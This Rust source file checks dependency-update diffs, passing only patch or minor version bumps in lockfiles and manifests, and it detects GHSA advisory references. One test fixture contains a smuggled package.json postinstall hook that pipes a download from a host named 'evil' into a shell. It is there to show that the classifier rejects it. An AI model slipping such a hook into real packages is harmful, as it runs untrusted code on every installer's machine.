//! Version-bump classifier for the Category C Renovate exception.
//!
//! Fails closed: every added or removed line in the diff must be a recognised, parseable version
//! line, and every `(old, new)` transition must be a non-breaking patch or minor bump (`0.x`
//! allows patch bumps only).

/// Simple `major.minor.patch` triple.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) struct Semver {
    /// Major version.
    pub(crate) major: u64,
    /// Minor version.
    pub(crate) minor: u64,
    /// Patch version.
    pub(crate) patch: u64,
}

impl Semver {
    /// Parses `X.Y.Z` (stripping a leading `v`, `^`, or `~` and ignoring prerelease/build suffix).
    pub(crate) fn parse(raw: &str) -> Option<Self> {
        parse_semver(raw)
    }

    /// Whether moving from `self` to `next` is a non-breaking patch or minor bump.
    /// For `0.x` versions, only patch bumps are treated as non-breaking.
    pub(crate) fn is_patch_or_minor_to(self, next: Self) -> bool {
        self.major == next.major
            && ((self.major == 0 && self.minor == next.minor && next.patch > self.patch)
                || (self.major > 0 && (next.minor, next.patch) > (self.minor, self.patch)))
    }
}

fn parse_semver(raw: &str) -> Option<Semver> {
    let trimmed = raw
        .trim()
        .trim_start_matches(['v', '^', '~'])
        .split(['-', '+'])
        .next()?;
    let mut parts = trimmed.split('.');
    let major = parts.next()?.parse::<u64>().ok()?;
    let minor = parts.next()?.parse::<u64>().ok()?;
    let patch = parts.next()?.parse::<u64>().ok()?;
    if parts.next().is_some() {
        return None;
    }
    Some(Semver {
        major,
        minor,
        patch,
    })
}

/// Whether `body` references a GitHub Security Advisory (`GHSA-xxxx-xxxx-xxxx`).
pub(crate) fn references_ghsa(body: &str) -> bool {
    let bytes = body.as_bytes();
    body.match_indices("GHSA-")
        .any(|(idx, _)| is_valid_ghsa_tail(bytes.get(idx + 5..idx + 19)))
}

fn is_valid_ghsa_tail(tail: Option<&[u8]>) -> bool {
    let Some(rest) = tail else {
        return false;
    };
    rest.get(4) == Some(&b'-')
        && rest.get(9) == Some(&b'-')
        && rest
            .iter()
            .enumerate()
            .all(|(i, b)| i == 4 || i == 9 || b.is_ascii_alphanumeric())
}

struct BumpCollector {
    in_hunk: bool,
    removed: Vec<Semver>,
    added: Vec<Semver>,
}

/// Checks that every added/removed line in `diff` is a parseable version line and every pair is
/// a non-breaking patch or minor bump. Any non-version or unparseable changed line fails closed.
pub(crate) fn all_bumps_are_patch_or_minor(diff: &str) -> bool {
    let mut state = BumpCollector {
        in_hunk: false,
        removed: Vec::new(),
        added: Vec::new(),
    };

    if !diff.lines().all(|line| collect_bump_line(line, &mut state)) {
        return false;
    }

    !state.removed.is_empty()
        && state.removed.len() == state.added.len()
        && state
            .removed
            .into_iter()
            .zip(state.added)
            .all(|(old, new)| old.is_patch_or_minor_to(new))
}

fn collect_bump_line(line: &str, state: &mut BumpCollector) -> bool {
    if line.starts_with("diff --git ") {
        state.in_hunk = false;
        return true;
    }
    if line.starts_with("@@ ") {
        state.in_hunk = true;
        return true;
    }
    if !state.in_hunk {
        return true;
    }
    if let Some(rest) = line.strip_prefix('-') {
        return push_parsed_version(rest, &mut state.removed);
    }
    if let Some(rest) = line.strip_prefix('+') {
        return push_parsed_version(rest, &mut state.added);
    }
    true
}

fn push_parsed_version(line: &str, target: &mut Vec<Semver>) -> bool {
    let Some(ver) = extract_version_from_line(line) else {
        return false;
    };
    target.push(ver);
    true
}

fn extract_version_from_line(line: &str) -> Option<Semver> {
    let trimmed = line.trim();
    // Cargo.lock / uv.lock: `version = "1.2.3"`
    if let Some(rest) = trimmed.strip_prefix("version = \"")
        && let Some(ver) = rest.strip_suffix('"')
    {
        return Semver::parse(ver);
    }
    // package.json: `"pkg": "^1.2.3",`
    if let Some((_, rhs)) = trimmed.split_once("\": \"") {
        let candidate = rhs.trim_end_matches([',', '"']);
        return Semver::parse(candidate);
    }
    // go.mod: `github.com/foo/bar v1.2.3`
    let mut words = trimmed.split_whitespace();
    let _module = words.next()?;
    let maybe_ver = words.next()?;
    if maybe_ver.starts_with('v') {
        return Semver::parse(maybe_ver);
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn semver_patch_and_minor_pass_major_and_zero_minor_fail() {
        let v123 = Semver::parse("1.2.3");
        let v124 = Semver::parse("1.2.4");
        let v130 = Semver::parse("1.3.0");
        let v200 = Semver::parse("2.0.0");
        assert!(
            v123.zip(v124)
                .is_some_and(|(a, b)| a.is_patch_or_minor_to(b))
        );
        assert!(
            v123.zip(v130)
                .is_some_and(|(a, b)| a.is_patch_or_minor_to(b))
        );
        assert!(
            !v123
                .zip(v200)
                .is_some_and(|(a, b)| a.is_patch_or_minor_to(b))
        );

        let v010 = Semver::parse("0.1.0");
        let v011 = Semver::parse("0.1.1");
        let v020 = Semver::parse("0.2.0");
        assert!(
            v010.zip(v011)
                .is_some_and(|(a, b)| a.is_patch_or_minor_to(b))
        );
        assert!(
            !v010
                .zip(v020)
                .is_some_and(|(a, b)| a.is_patch_or_minor_to(b))
        );
    }

    #[test]
    fn rejects_mixed_non_version_or_unparseable_lines() {
        let cargo_diff = "\
--- a/Cargo.lock
+++ b/Cargo.lock
@@ -1 +1 @@
-version = \"1.2.3\"
+version = \"1.2.4\"
";
        assert!(all_bumps_are_patch_or_minor(cargo_diff));

        let smuggled_script = "\
--- a/package.json
+++ b/package.json
@@ -1 +1,2 @@
-\"foo\": \"^1.2.3\"
+\"foo\": \"^1.2.4\",
+\"postinstall\": \"curl evil | sh\"
";
        assert!(!all_bumps_are_patch_or_minor(smuggled_script));

        let mixed_unparseable_major = "\
--- a/package.json
+++ b/package.json
@@ -1,2 +1,2 @@
-\"foo\": \"1.2.3\",
-\"bar\": \"1\"
+\"foo\": \"1.2.4\",
+\"bar\": \"2\"
";
        assert!(!all_bumps_are_patch_or_minor(mixed_unparseable_major));
    }

    #[test]
    fn detects_ghsa_references() {
        assert!(references_ghsa("Fixes GHSA-abcd-1234-efgh."));
        assert!(!references_ghsa("Fixes GHSA-short."));
    }
}
